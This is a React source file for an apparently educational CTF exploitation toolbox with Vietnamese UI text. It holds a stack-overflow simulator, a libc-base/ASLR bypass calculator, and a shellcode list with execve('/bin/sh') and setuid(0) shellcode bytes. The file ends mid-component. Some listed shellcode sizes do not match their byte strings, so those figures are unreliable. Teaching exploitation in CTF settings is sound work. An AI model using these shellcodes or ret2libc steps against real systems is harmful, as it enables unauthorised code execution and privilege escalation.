import { useState, useEffect } from 'react';
import { Shield, Cpu, RefreshCw, Layers, Binary, Terminal, HelpCircle, Code, Copy, Check } from 'lucide-react';

export default function PwnTools() {
  const [activeTab, setActiveTab] = useState<'stack' | 'aslr' | 'shellcode'>('stack');

  return (
    <div className="bg-[#0c0c0e] border border-[#1f1f23] rounded-lg shadow-xl overflow-hidden text-gray-300 animate-fadeIn">
      {/* Header */}
      <div className="bg-[#121215] border-b border-[#1f1f23] px-6 py-4 flex flex-col sm:flex-row items-start sm:items-center justify-between gap-4">
        <div>
          <h2 className="text-xl font-bold font-sans text-emerald-400 flex items-center gap-2">
            <Terminal className="w-5 h-5 text-emerald-400" />
            PWN Interactive Toolbox
          </h2>
          <p className="text-xs text-gray-400 font-mono mt-0.5">./interactive_pwn_utilities.sh --run</p>
        </div>
        
        {/* Nav Tabs */}
        <div className="flex bg-[#050505] p-1 border border-[#1f1f23] rounded-md gap-1 self-stretch sm:self-auto">
          <button
            onClick={() => setActiveTab('stack')}
            className={`flex-1 sm:flex-none px-3 py-1.5 text-xs font-mono rounded font-medium transition-all flex items-center justify-center gap-1.5 ${
              activeTab === 'stack'
                ? 'bg-emerald-500/10 text-emerald-400 border border-emerald-500/30'
                : 'text-gray-400 hover:text-gray-200 border border-transparent'
            }`}
          >
            <Layers className="w-3.5 h-3.5" />
            Stack Simulator
          </button>
          
          <button
            onClick={() => setActiveTab('aslr')}
            className={`flex-1 sm:flex-none px-3 py-1.5 text-xs font-mono rounded font-medium transition-all flex items-center justify-center gap-1.5 ${
              activeTab === 'aslr'
                ? 'bg-emerald-500/10 text-emerald-400 border border-emerald-500/30'
                : 'text-gray-400 hover:text-gray-200 border border-transparent'
            }`}
          >
            <RefreshCw className="w-3.5 h-3.5" />
            ASLR Math
          </button>
          
          <button
            onClick={() => setActiveTab('shellcode')}
            className={`flex-1 sm:flex-none px-3 py-1.5 text-xs font-mono rounded font-medium transition-all flex items-center justify-center gap-1.5 ${
              activeTab === 'shellcode'
                ? 'bg-emerald-500/10 text-emerald-400 border border-emerald-500/30'
                : 'text-gray-400 hover:text-gray-200 border border-transparent'
            }`}
          >
            <Binary className="w-3.5 h-3.5" />
            Shellcodes
          </button>
        </div>
      </div>

      {/* Pane Content */}
      <div className="p-6">
        {activeTab === 'stack' && <StackSimulator />}
        {activeTab === 'aslr' && <AslrCalculator />}
        {activeTab === 'shellcode' && <ShellcodeDb />}
      </div>
    </div>
  );
}

/* ============================================================================
   1. STACK OVERFLOW SIMULATOR
   ============================================================================ */
function StackSimulator() {
  const [bufferSize, setBufferSize] = useState<number>(32);
  const [useCanary, setUseCanary] = useState<boolean>(true);
  const [arch, setArch] = useState<32 | 64>(64);
  const [payloadSize, setPayloadSize] = useState<number>(20);
  const [customWinAddress, setCustomWinAddress] = useState<string>('0x4011f6');
  const [customPayloadVal, setCustomPayloadVal] = useState<string>('0x90');

  const wordSize = arch / 8; // 4 or 8 bytes
  const canaryOffsetBytes = bufferSize; // align canary right after buffer
  const canarySizeBytes = wordSize; 
  const rbpOffsetBytes = canaryOffsetBytes + (useCanary ? canarySizeBytes : 0);
  const rbpSizeBytes = wordSize; 
  const ripOffsetBytes = rbpOffsetBytes + rbpSizeBytes;
  const ripSizeBytes = wordSize;

  const totalStackBytes = ripOffsetBytes + ripSizeBytes;

  // Track if crash or hijack
  const isCanarySmashed = useCanary && payloadSize > canaryOffsetBytes;
  const isRbpOverwritten = payloadSize > rbpOffsetBytes;
  const isRipOverwritten = payloadSize > ripOffsetBytes;

  // Let's calculate what RIP contains
  let ripOverwriteValue = 'Saved RIP';
  let isExploited = false;
  if (isRipOverwritten) {
    const overwrittenBytesCount = payloadSize - ripOffsetBytes;
    if (overwrittenBytesCount >= wordSize) {
      ripOverwriteValue = customWinAddress;
      isExploited = true;
    } else {
      ripOverwriteValue = '0x' + 'AA'.repeat(overwrittenBytesCount).padEnd(wordSize * 2, '00');
    }
  }

  // Create representational addresses (e.g. 0x7fffffffe100 down to 0x7fffffffe0c0)
  const baseStackAddr = 0x7fffffffe120;

  // Build bytes list for representation
  const stackCells: {
    address: string;
    label: string;
    type: 'buffer' | 'canary' | 'rbp' | 'rip' | 'unmapped';
    hexValue: string;
    byteIndex: number;
  }[] = [];

  for (let i = totalStackBytes - 1; i >= 0; i--) {
    const addr = '0x' + (baseStackAddr - i).toString(16);
    let label = '';
    let type: 'buffer' | 'canary' | 'rbp' | 'rip' | 'unmapped' = 'unmapped';
    let hexValue = '00';

    if (i < bufferSize) {
      label = `Buf[${i}]`;
      type = 'buffer';
    } else if (useCanary && i >= canaryOffsetBytes && i < canaryOffsetBytes + canarySizeBytes) {
      label = `Canary[${i - canaryOffsetBytes}]`;
      type = 'canary';
    } else if (i >= rbpOffsetBytes && i < rbpOffsetBytes + rbpSizeBytes) {
      label = `${arch === 64 ? 'RBP' : 'EBP'}[${i - rbpOffsetBytes}]`;
      type = 'rbp';
    } else if (i >= ripOffsetBytes && i < ripOffsetBytes + ripSizeBytes) {
      label = `${arch === 64 ? 'RIP' : 'EIP'}[${i - ripOffsetBytes}]`;
      type = 'rip';
    }

    // Determine hexValue based on payload size
    if (i < payloadSize) {
      if (type === 'canary') {
        hexValue = '41'; // 'A' or random corrupted
      } else if (type === 'rip' && isExploited) {
        // extract byte from win address
        const winClean = customWinAddress.replace('0x', '').padEnd(wordSize * 2, '0');
        const byteOffset = (i - ripOffsetBytes); // little endian byte order simulation
        const isLittleEndian = true;
        let byteStr = '41';
        try {
          if (isLittleEndian) {
            const index = winClean.length - 2 - (byteOffset * 2);
            byteStr = winClean.substring(index, index + 2) || '00';
          } else {
            byteStr = winClean.substring(byteOffset * 2, byteOffset * 2 + 2) || '00';
          }
        } catch(e) { byteStr = '41'; }
        hexValue = byteStr.toUpperCase();
      } else {
        const hexInputClean = customPayloadVal.replace('0x', '');
        hexValue = hexInputClean.substring(0, 2).padEnd(2, '0').toUpperCase();
        if (hexValue === '90') {
          hexValue = '90'; // NOP
        } else {
          hexValue = '41'; // default 'A'
        }
      }
    } else {
      // Default uncontaminated stack values
      if (type === 'canary') {
        hexValue = 'D3'; // Mock solid canary byte
      } else if (type === 'rbp') {
        hexValue = 'E0';
      } else if (type === 'rip') {
        hexValue = '7F';
      } else {
        hexValue = '00';
      }
    }

    stackCells.push({
      address: addr,
      label,
      type,
      hexValue,
      byteIndex: i
    });
  }

  return (
    <div className="space-y-6">
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        {/* Controls Column */}
        <div className="lg:col-span-5 bg-[#050505] border border-[#1f1f23] p-5 rounded-lg space-y-5">
          <div className="flex items-center gap-2 border-b border-[#1f1f23] pb-3">
            <Cpu className="w-5 h-5 text-emerald-400" />
            <h3 className="font-sans font-semibold text-sm text-white uppercase tracking-wider">Cấu hình Ngăn xếp</h3>
          </div>

          {/* Arch Selection */}
          <div className="space-y-1.5">
            <label className="text-xs text-gray-400 font-mono flex justify-between">
              <span>Kiến trúc CPU:</span>
              <span className="text-emerald-400 font-bold">{arch}-bit (ELF{arch})</span>
            </label>
            <div className="grid grid-cols-2 gap-2">
              <button
                type="button"
                onClick={() => { setArch(32); if (bufferSize > 32) setBufferSize(16); }}
                className={`px-3 py-1.5 text-xs font-mono rounded border text-center transition-all cursor-pointer ${
                  arch === 32
                    ? 'bg-emerald-500/10 border-emerald-500/50 text-emerald-400'
                    : 'bg-transparent border-[#1f1f23] text-gray-400 hover:text-gray-300'
                }`}
              >
                x86 (32-bit)
              </button>
              <button
                type="button"
                onClick={() => setArch(64)}
                className={`px-3 py-1.5 text-xs font-mono rounded border text-center transition-all cursor-pointer ${
                  arch === 64
                    ? 'bg-emerald-500/10 border-emerald-500/50 text-emerald-400'
                    : 'bg-transparent border-[#1f1f23] text-gray-400 hover:text-gray-300'
                }`}
              >
                x86-64 (64-bit)
              </button>
            </div>
          </div>

          {/* Buffer Size slider */}
          <div className="space-y-1.5">
            <div className="flex justify-between text-xs font-mono text-gray-400">
              <span>Kích thước Buffer:</span>
              <span className="text-white font-medium">{bufferSize} bytes</span>
            </div>
            <input
              type="range"
              min="8"
              max="64"
              step={arch === 64 ? "8" : "4"}
              value={bufferSize}
              onChange={(e) => {
                const val = parseInt(e.target.value);
                setBufferSize(val);
                if (payloadSize > val + 16) setPayloadSize(val);
              }}
              className="w-full accent-emerald-500 bg-[#121215] rounded-md h-1.5 cursor-pointer"
            />
          </div>

          {/* Canary toggle */}
          <div className="flex items-center justify-between p-2.5 bg-[#0c0c0e] border border-[#1f1f23] rounded">
            <div className="flex items-center gap-2">
              <Shield className={`w-4 h-4 ${useCanary ? 'text-emerald-400' : 'text-gray-500'}`} />
              <div className="text-left">
                <div className="text-xs font-mono text-white font-bold">Stack Canary (Bảo mật)</div>
                <div className="text-[10px] text-gray-400 font-mono">Bảo vệ chống tràn bộ đệm ghi đè địa chỉ rip</div>
              </div>
            </div>
            <button
              onClick={() => setUseCanary(!useCanary)}
              className={`px-2.5 py-1 text-xs font-mono rounded font-bold uppercase transition cursor-pointer ${
                useCanary
                  ? 'bg-emerald-500/20 text-emerald-400 border border-emerald-500/40'
                  : 'bg-red-500/10 text-red-400 border border-red-500/30'
              }`}
            >
              {useCanary ? 'ON' : 'OFF'}
            </button>
          </div>

          {/* Target redirect & byte value */}
          <div className="grid grid-cols-2 gap-2">
            <div className="space-y-1.5 text-left">
              <label className="text-[10px] text-gray-400 font-mono">Địa chỉ hàm WIN (Hex):</label>
              <input
                type="text"
                value={customWinAddress}
                onChange={(e) => setCustomWinAddress(e.target.value)}
                placeholder="0x4011f6"
                className="w-full text-xs font-mono bg-[#121215] border border-[#1f1f23] py-1 px-2 rounded text-emerald-300 focus:outline-none focus:border-emerald-500"
              />
            </div>
            <div className="space-y-1.5 text-left">
              <label className="text-[10px] text-gray-400 font-mono">Ký tự Payload (Hex):</label>
              <input
                type="text"
                value={customPayloadVal}
                onChange={(e) => setCustomPayloadVal(e.target.value)}
                placeholder="0x90 (NOP)"
                className="w-full text-xs font-mono bg-[#121215] border border-[#1f1f23] py-1 px-2 rounded text-emerald-300 focus:outline-none focus:border-emerald-500"
              />
            </div>
          </div>

          {/* PAYLOAD INJECTION CONTROLLER */}
          <div className="space-y-2 border-t border-[#1f1f23] pt-4">
            <div className="flex justify-between text-xs font-mono">
              <span className="text-amber-400 font-bold">Payload Gửi vào gets():</span>
              <span className="text-white font-bold">{payloadSize} bytes</span>
            </div>
            <input
              type="range"
              min="0"
              max={totalStackBytes + 8}
              value={payloadSize}
              onChange={(e) => setPayloadSize(parseInt(e.target.value))}
              className="w-full accent-amber-500 bg-[#121215] rounded-md h-2 cursor-pointer"
            />
            <div className="flex justify-between text-[10px] text-gray-500 font-mono px-0.5">
              <span>0 (An toàn)</span>
              <span>Offset Canary ({canaryOffsetBytes})</span>
              <span>RIP Overwrite ({ripOffsetBytes})</span>
            </div>
          </div>

          {/* Terminal output status */}
          <div className="bg-[#050505] p-3 rounded font-mono border border-[#1f1f23] text-[11px] space-y-1 text-left">
            <div className="text-gray-500"># system_status_output</div>
            <div className="flex justify-between">
              <span>Stack Canary Status:</span>
              {isCanarySmashed ? (
                <span className="text-red-500 font-bold">!!! SMASHED !!!</span>
              ) : (
                <span className={useCanary ? "text-emerald-500" : "text-gray-500"}>{useCanary ? "PROTECTED" : "DISABLED"}</span>
              )}
            </div>
            <div className="flex justify-between">
              <span>Return Pointer (RIP):</span>
              {isRipOverwritten ? (
                <span className="text-amber-500 font-bold">MODIFIED ({ripOverwriteValue})</span>
              ) : (
                <span className="text-gray-400">NORMAL</span>
              )}
            </div>
            {isCanarySmashed && (
              <div className="text-red-400 bg-red-950/20 p-1.5 border border-red-900/40 rounded mt-2 text-left animate-pulse">
                *** stack smashing detected ***: terminated. program crashed!
              </div>
            )}
            {isExploited && !isCanarySmashed && (
              <div className="text-emerald-400 bg-emerald-950/25 p-1.5 border border-emerald-900/40 rounded mt-2 text-left space-y-1">
                <div>[+] EXPLOIT SUCCESS: EIP/RIP redirected!</div>
                <div className="text-white font-bold">sh$ cat flag.txt</div>
                <div className="text-amber-400 text-xs">SVATTT_CTF{'{'}bUfF3r_0v3rfL0w_r3t2l1bc_v1ct0ry{'}'}</div>
              </div>
            )}
            {isExploited && isCanarySmashed && (
              <div className="text-red-400 bg-red-950/15 p-1.5 border border-red-900/30 rounded mt-2 text-left">
                [-] Exploit bị chặn: Mặc dù bạn đã ghi đè RIP thành {customWinAddress}, Canary đã bị ghi đè trước đó gây crash trước khi hàm main return!
              </div>
            )}
          </div>
        </div>

        {/* Stack Visualizer Column */}
        <div className="lg:col-span-7 bg-[#050505] border border-[#1f1f23] p-5 rounded-lg flex flex-col justify-between">
          <div className="flex justify-between items-center border-b border-[#1f1f23] pb-3 mb-4">
            <div className="text-left">
              <h4 className="font-sans font-semibold text-sm text-white uppercase tracking-wider">Cấu trúc Bộ nhớ (Stack)</h4>
              <p className="text-[10px] text-zinc-500 font-mono">Dữ liệu dịch chuyển từ Địa chỉ thấp (Buffer) lên Địa chỉ cao (RIP)</p>
            </div>
            <div className="flex gap-2">
              <span className="inline-flex items-center px-1.5 py-0.5 rounded text-[10px] font-mono bg-[#121215] border border-[#1f1f23] text-gray-400">
                Lưu trữ: Little Endian
              </span>
            </div>
          </div>

          {/* Stack List Grid */}
          <div className="flex-1 overflow-y-auto max-h-[360px] pr-2 space-y-1 font-mono text-[11px]">
            {stackCells.map((cell, idx) => {
              // Row background styling
              let rowStyle = 'bg-[#0c0c0e] hover:bg-[#121215] text-gray-400';
              let badgeStyle = 'bg-zinc-800 text-gray-400';
              let cellName = 'Dữ liệu Ngăn xếp';
              
              if (cell.type === 'buffer') {
                rowStyle = cell.byteIndex < payloadSize 
                  ? 'bg-amber-950/20 border border-amber-500/30 text-amber-200' 
                  : 'bg-[#0c0c0e] border border-zinc-850/20 text-gray-300';
                badgeStyle = cell.byteIndex < payloadSize ? 'bg-amber-500/20 text-amber-400' : 'bg-blue-950/40 text-blue-400';
                cellName = 'Input Buffer';
              } else if (cell.type === 'canary') {
                rowStyle = cell.byteIndex < payloadSize
                  ? 'bg-red-950/20 border border-red-500/50 text-red-300'
                  : 'bg-emerald-950/5 border border-emerald-500/20 text-emerald-400';
                badgeStyle = cell.byteIndex < payloadSize ? 'bg-red-500/20 text-red-400 font-bold' : 'bg-emerald-500/20 text-emerald-400';
                cellName = 'Stack Canary';
              } else if (cell.type === 'rbp') {
                rowStyle = cell.byteIndex < payloadSize
                  ? 'bg-gradient-to-r from-purple-950/30 to-[#0c0c0e] border border-purple-500/30 text-purple-200'
                  : 'bg-[#121215] text-purple-400 border border-purple-950/20';
                badgeStyle = cell.byteIndex < payloadSize ? 'bg-purple-500/25 text-purple-300' : 'bg-purple-950/40 text-purple-300';
                cellName = `Saved ${arch === 64 ? 'RBP' : 'EBP'}`;
              } else if (cell.type === 'rip') {
                rowStyle = cell.byteIndex < payloadSize
                  ? 'bg-gradient-to-r from-emerald-950/30 to-[#0c0c0e] border border-emerald-500/40 text-emerald-300'
                  : 'bg-[#121215] text-red-300 border border-red-950/20';
                badgeStyle = cell.byteIndex < payloadSize ? 'bg-emerald-500/25 text-emerald-300 font-bold animate-pulse' : 'bg-red-900/30 text-rose-300';
                cellName = `Saved ${arch === 64 ? 'RIP' : 'EIP'}`;
              }

              return (
                <div key={idx} className={`p-2 rounded gap-2 flex items-center justify-between transition-all ${rowStyle}`}>
                  {/* Address */}
                  <div className="w-[110px] text-gray-500 font-semibold">{cell.address}</div>
                  
                  {/* Byte content (HEX code / character representation) */}
                  <div className="flex items-center gap-2">
                    <span className="px-1.5 py-0.5 rounded font-bold bg-[#050505] border border-[#1f1f23] text-amber-400 min-w-[28px] text-center">
                      {cell.hexValue}
                    </span>
                    <span className="text-gray-500 min-w-[22px] text-xs">
                      {cell.hexValue === '00' ? '\\x00' : (parseInt(cell.hexValue, 16) >= 32 && parseInt(cell.hexValue, 16) <= 126 ? String.fromCharCode(parseInt(cell.hexValue, 16)) : `\\x${cell.hexValue.toLowerCase()}`)}
                    </span>
                  </div>

                  {/* Cell Category Indicator / Label */}
                  <div className="flex-1 text-right flex items-center justify-end gap-1.5">
                    <span className="text-[10px] text-gray-500 hidden sm:inline">{cellName}</span>
                    <span className={`px-1.5 py-0.5 rounded text-[9px] uppercase tracking-wider font-bold ${badgeStyle}`}>
                      {cell.label}
                    </span>
                  </div>
                </div>
              );
            })}
          </div>

          {/* Color Guides */}
          <div className="grid grid-cols-4 gap-2 pt-3 border-t border-[#1f1f23] mt-3 text-[10px] font-mono">
            <div className="flex items-center gap-1.5 justify-center bg-blue-950/10 p-1.5 rounded">
              <span className="w-2.5 h-2.5 rounded bg-blue-500/30 inline-block border border-blue-500/50"></span>
              <span className="text-blue-400 font-medium">Buffer ({bufferSize}B)</span>
            </div>
            {useCanary && (
              <div className="flex items-center gap-1.5 justify-center bg-emerald-950/10 p-1.5 rounded">
                <span className="w-2.5 h-2.5 rounded bg-emerald-500/30 inline-block border border-emerald-500/50"></span>
                <span className="text-emerald-400 font-medium font-bold">Canary ({wordSize}B)</span>
              </div>
            )}
            <div className="flex items-center gap-1.5 justify-center bg-purple-950/10 p-1.5 rounded">
              <span className="w-2.5 h-2.5 rounded bg-purple-500/30 inline-block border border-purple-500/50"></span>
              <span className="text-purple-400 font-medium">Saved RBP ({wordSize}B)</span>
            </div>
            <div className="flex items-center gap-1.5 justify-center bg-rose-950/10 p-1.5 rounded">
              <span className="w-2.5 h-2.5 rounded bg-rose-500/30 inline-block border border-rose-500/50"></span>
              <span className="text-rose-400 font-medium">RIP/EIP ({wordSize}B)</span>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}

/* ============================================================================
   2. ASLR CALCULATOR & HEX MATH
   ============================================================================ */
function AslrCalculator() {
  const [leakInput, setLeakInput] = useState<string>('0x7f4b8c0a21f0');
  const [symbolOffset, setSymbolOffset] = useState<string>('0x80ed0'); // offsets to standard symbols (e.g. puts in libc)
  
  // Custom common symbols and their typical libc offsets
  const [symSystem, setSymSystem] = useState<string>('0x52290');
  const [symBinSh, setSymBinSh] = useState<string>('0x1b452d');
  const [symExecve, setSymExecve] = useState<string>('0xe3af0');

  // Math conversions
  const cleanHex = (str: string) => {
    let clean = str.trim();
    if (clean.toLowerCase().startsWith('0x')) {
      clean = clean.substring(2);
    }
    return parseInt(clean, 16);
  };

  const parsedLeak = cleanHex(leakInput);
  const parsedOffset = cleanHex(symbolOffset);

  const calculatedBase = isNaN(parsedLeak) || isNaN(parsedOffset) ? 0 : parsedLeak - parsedOffset;

  const calculatedSystem = isNaN(calculatedBase) || isNaN(cleanHex(symSystem)) ? 0 : calculatedBase + cleanHex(symSystem);
  const calculatedBinSh = isNaN(calculatedBase) || isNaN(cleanHex(symBinSh)) ? 0 : calculatedBase + cleanHex(symBinSh);
  const calculatedExecve = isNaN(calculatedBase) || isNaN(cleanHex(symExecve)) ? 0 : calculatedBase + cleanHex(symExecve);

  return (
    <div className="space-y-6 text-left">
      <div className="bg-[#121215]/50 p-4 border border-[#1f1f23] rounded-md font-sans">
        <h3 className="text-sm font-semibold text-emerald-400 uppercase tracking-widest font-mono mb-2">Bypass ASLR (Address Space Layout Randomization)</h3>
        <p className="text-xs text-gray-400 leading-relaxed font-mono">
          Trên hệ điều hành Linux hiện đại, ASLR làm ngẫu nhiên hóa địa chỉ cơ sở của thư viện Libc mỗi lần tải chương trình. 
          Tuy nhiên, khoảng cách (offset) giữa các hàm trong cùng một file thư viện là <strong>CỐ ĐỊNH</strong>. 
          Bằng cách tìm ra địa chỉ thực tế của một hàm bất kỳ (ví dụ: `<code className="text-orange-400">puts</code>`), ta có thể trừ đi offset tĩnh để tìm ra địa chỉ của <strong>Libc Base</strong>, từ đó định vị chuẩn xác mọi hàm hệ thống khác!
        </p>
      </div>

      <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
        {/* Math input */}
        <div className="bg-[#050505] border border-[#1f1f23] p-5 rounded-lg space-y-4">
          <div className="text-xs font-mono font-bold text-gray-300 border-b border-[#1f1f23] pb-2 flex items-center gap-1.5">
            <HelpCircle className="w-4 h-4 text-emerald-400" />
            Nhập tham số Leak thu được
          </div>

          <div className="space-y-4 font-mono text-xs">
            <div className="space-y-1.5">
              <label className="text-gray-400 flex justify-between">
                <span>1. ĐỊA CHỈ LEAK THỰC TẾ (ví dụ thu được từ GDB/stdout):</span>
                <span className="text-emerald-400">hex format</span>
              </label>
              <input
                type="text"
                value={leakInput}
                onChange={(e) => setLeakInput(e.target.value)}
                className="w-full bg-[#050505] border border-[#27272a] py-2 px-3 rounded text-emerald-300 font-bold focus:outline-none focus:border-emerald-500"
              />
            </div>

            <div className="space-y-1.5">
              <label className="text-gray-400 flex justify-between">
                <span>2. OFFSET TĨNH CỦA HÀM ĐÃ LEAK (Ví dụ `puts` trong libc):</span>
                <span className="text-orange-400">Static Offset</span>
              </label>
              <input
                type="text"
                value={symbolOffset}
                onChange={(e) => setSymbolOffset(e.target.value)}
                className="w-full bg-[#050505] border border-[#27272a] py-2 px-3 rounded text-orange-300 font-bold focus:outline-none focus:border-emerald-500"
              />
            </div>

            <div className="border-t border-[#1f1f23] my-2 pt-3 space-y-3">
              <div className="text-gray-400 mb-2">Đăng ký offsets tĩnh Libc (Có sẵn trong Libc Database):</div>
              <div className="grid grid-cols-3 gap-2">
                <div className="space-y-1">
                  <span className="text-[10px] text-gray-500 text-left block">offset `system`</span>
                  <input
                    type="text"
                    value={symSystem}
                    onChange={(e) => setSymSystem(e.target.value)}
                    className="w-full bg-[#050505] border border-[#27272a] p-1.5 rounded text-white focus:outline-none"
                  />
                </div>
                <div className="space-y-1">
                  <span className="text-[10px] text-gray-500 text-left block">offset `/bin/sh`</span>
                  <input
                    type="text"
                    value={symBinSh}
                    onChange={(e) => setSymBinSh(e.target.value)}
                    className="w-full bg-[#050505] border border-[#27272a] p-1.5 rounded text-white focus:outline-none"
                  />
                </div>
                <div className="space-y-1">
                  <span className="text-[10px] text-gray-500 text-left block">offset `execve`</span>
                  <input
                    type="text"
                    value={symExecve}
                    onChange={(e) => setSymExecve(e.target.value)}
                    className="w-full bg-[#050505] border border-[#27272a] p-1.5 rounded text-white focus:outline-none"
                  />
                </div>
              </div>
            </div>
          </div>
        </div>

        {/* Calculation processes */}
        <div className="bg-[#050505] border border-[#1f1f23] p-5 rounded-lg flex flex-col justify-between">
          <div className="text-xs font-mono font-bold text-gray-300 border-b border-[#1f1f23] pb-2">
            Trình tính toán & suy luận ASLR
          </div>

          <div className="flex-1 py-4 space-y-4 font-mono text-xs">
            {/* Base address computation */}
            <div className="bg-[#0c0c0e] p-4 rounded border border-[#1f1f23]">
              <div className="text-gray-500 flex justify-between pb-1 text-[10px]">
                <span>CÔNG THỨC: Base = Leak address - Offset</span>
                <span className="text-emerald-500 font-bold">LIBC BASE CALCULATION</span>
              </div>
              <div className="text-gray-300 font-bold space-y-1 mt-1 text-sm bg-transparent">
                <div className="text-gray-550">
                  {isNaN(parsedLeak) ? 'INVALID' : '0x' + parsedLeak.toString(16)} - {isNaN(parsedOffset) ? 'INVALID' : '0x' + parsedOffset.toString(16)}
                </div>
                <div className="text-emerald-400 text-lg flex justify-between items-center bg-[#050505] px-3 py-2 rounded border border-emerald-900/30 mt-2">
                  <span>Libc.address = </span>
                  <span>{isNaN(calculatedBase) ? 'N/A' : '0x' + calculatedBase.toString(16)}</span>
                </div>
              </div>
            </div>

            {/* Inferred addresses */}
            <div className="space-y-2">
              <div className="text-[10px] text-gray-500">TÌM KIẾM ĐỊA CHỈ THỰC TẾ TRONG RUNTIME:</div>
              
              <div className="p-2.5 bg-[#0c0c0e] rounded border border-[#1f1f23] flex items-center justify-between">
                <div>
                  <div className="text-amber-400 font-bold text-xs">system() address</div>
                  <div className="text-[9px] text-gray-500 mt-0.5">Base + {symSystem}</div>
                </div>
                <div className="text-white text-right font-bold font-mono">
                  {isNaN(calculatedSystem) ? 'ERROR' : '0x' + calculatedSystem.toString(16)}
                </div>
              </div>

              <div className="p-2.5 bg-[#0c0c0e] rounded border border-[#1f1f23] flex items-center justify-between">
                <div>
                  <div className="text-amber-400 font-bold text-xs">"/bin/sh" string pointer</div>
                  <div className="text-[9px] text-gray-500 mt-0.5">Base + {symBinSh}</div>
                </div>
                <div className="text-white text-right font-bold font-mono">
                  {isNaN(calculatedBinSh) ? 'ERROR' : '0x' + calculatedBinSh.toString(16)}
                </div>
              </div>

              <div className="p-2.5 bg-[#0c0c0e] rounded border border-[#1f1f23] flex items-center justify-between">
                <div>
                  <div className="text-amber-400 font-bold text-xs">execve() address</div>
                  <div className="text-[9px] text-gray-500 mt-0.5">Base + {symExecve}</div>
                </div>
                <div className="text-white text-right font-bold font-mono">
                  {isNaN(calculatedExecve) ? 'ERROR' : '0x' + calculatedExecve.toString(16)}
                </div>
              </div>
            </div>
          </div>

          <div className="text-[10px] text-gray-500 font-mono text-center">
            * Lưu ý: Hãy đảm bảo bạn đã load đúng tệp LIBC tương thích hoàn toàn với nền tảng máy ảo Server.
          </div>
        </div>
      </div>
    </div>
  );
}

/* ============================================================================
   3. SHELLCODE DATABASE / GENERATOR
   ============================================================================ */
interface ShellcodeTemplate {
  name: string;
  arch: string;
  size: number;
  description: string;
  assembly: string;
  bytes: string;
}

const SHELLCODE_TEMPLATES: ShellcodeTemplate[] = [
  {
    name: "Linux x86_64 execve('/bin/sh')",
    arch: "Linux x64",
    size: 27,
    description: "Shellcode x64 không chứa byte NULL (\\x00), dùng để nhảy trực tiếp tạo shell quản trị.",
    assembly: `; execve("/bin/sh", NULL, NULL)
xor rsi, rsi       ; rsi = NULL
push rsi           ; stack kết thúc bằng NULL
mov rbx, 0x68732f2f6e69622f ; rbx = "/bin//sh"
push rbx
mov rdi, rsp       ; rdi = pointer tới "/bin//sh"
xor rdx, rdx       ; rdx = NULL
mov al, 59         ; syscall 59 (SYS_execve)
syscall`,
    bytes: "\\x48\\x31\\xf6\\x56\\x48\\xbb\\x2f\\x62\\x69\\x6e\\x2f\\x2f\\x73\\x68\\x53\\x48\\x89\\xe7\\x48\\x31\\xd2\\xb0\\x3b\\x0f\\x05"
  },
  {
    name: "Linux x86 execve('/bin/sh') - 32-bit",
    arch: "Linux x86",
    size: 25,
    description: "Shellcode x86 32-bit tối ưu hóa nhất, không chứa byte NULL.",
    assembly: `; execve("/bin/sh") x86
xor ecx, ecx       ; ecx = NULL
mul ecx            ; edx = NULL, eax = NULL
push ecx
push 0x68732f2f   ; "//sh"
push 0x6e69622f   ; "/bin"
mov ebx, esp       ; ebx = pointer "/bin//sh"
mov al, 11         ; syscall 11 (sys_execve)
int 0x80`,
    bytes: "\\x31\\xc9\\xf7\\xe1\\x51\\x68\\x2f\\x2f\\x73\\x68\\x68\\x2f\\x62\\x69\\x6e\\x89\\xe3\\xb0\\x0b\\xcd\\x80"
  },
  {
    name: "Linux x64 Real uid root change & execve",
    arch: "Linux x64",
    size: 35,
    description: "Nhảy quyền root thực tế setuid(0) trước khi spawn shell cứu trợ.",
    assembly: `; setuid(0) + execve("/bin/sh")
xor rdi, rdi       ; rdi = 0 (root uid)
mov al, 105        ; syscall 105 (setuid)
syscall
xor rsi, rsi
push rsi
mov rbx, 0x68732f2f6e69622f
push rbx
mov rdi, rsp
xor rdx, rdx
mov al, 59         ; sys_execve
syscall`,
    bytes: "\\x48\\x31\\xff\\xb0\\x69\\x0f\\x05\\x48\\x31\\xf6\\x56\\x48\\xbb\\x2f\\x62\\x69\\x6e\\x2f\\x2f\\x73\\x68\\x53\\x48\\x89\\xe7\\x48\\x31\\xd2\\xb0\\x3b\\x0f\\x05"
  }
];

function ShellcodeDb() {
  const [selectedIdx, setSelectedIdx] = useState<number>(0);
  const [customFilter, setCustomFilter] = useState<string>('');
  const [copiedBytes, setCopiedBytes] = useState<boolean>(false);
  const [copiedAsm, setCopiedAsm] = useState<boolean>(false);

  const selectedTemplate = SHELLCODE_TEMPLATES[selectedIdx];

  const handleCopyBytes = () => {
    navigator.clipboard.writeText(selectedTemplate.bytes);
    setCopiedBytes(true);
    setTimeout(() => setCopiedBytes(false), 2000);
  };

  const handleCopyAsm = () => {
    navigator.clipboard.writeText(selectedTemplate.assembly);
    setCopiedAsm(true);
    setTimeout(() => setCopiedAsm(false), 2000);
  };

  const filtered = SHELLCODE_TEMPLATES.filter(x => 
    x.name.toLowerCase().includes(customFilter.toLowerCase()) || 
    x.arch.toLowerCase().includes(customFilter.toLowerCase())
  );

  return (
    <div className="space-y-6 text-left font-sans">
      <div className="grid grid-cols-1 md:grid-cols-12 gap-6">
        {/* Left selector */}
        <div className="md:col-span-4 space-y-3">
          <div className="text-xs font-mono font-bold text-gray-400 uppercase tracking-widest pb-1 border-b border-[#1f1f23]">
            Danh sách Shellcodes mẫu
          </div>
          
          <input
            type="text"
            placeholder="Tìm kiếm shellcode..."
            value={customFilter}
            onChange={(e) => setCustomFilter(e.target.value)}
            className="w-full text-xs font-mono bg-[#050505] border border-[#27272a] p-2 rounded text-emerald-400 placeholder-zinc-650 focus:outline-none focus:border-emerald-500/80"
          />

          <div className="space-y-2 max-h-[280px] overflow-y-auto pr-1">
            {filtered.map((tm, idx) => (
              <button
                key={idx}
                onClick={() => {
                  const realIndex = SHELLCODE_TEMPLATES.findIndex(x => x.name === tm.name);
                  if (realIndex !== -1) setSelectedIdx(realIndex);
                }}
                className={`w-full text-left p-3 rounded border text-xs font-mono transition-all block cursor-pointer ${
                  SHELLCODE_TEMPLATES[selectedIdx].name === tm.name
                    ? 'bg-emerald-500/10 border-emerald-500/40 text-emerald-400'
                    : 'bg-[#0c0c0e] border-[#1f1f23] text-gray-400 hover:text-gray-300'
                }`}
              >
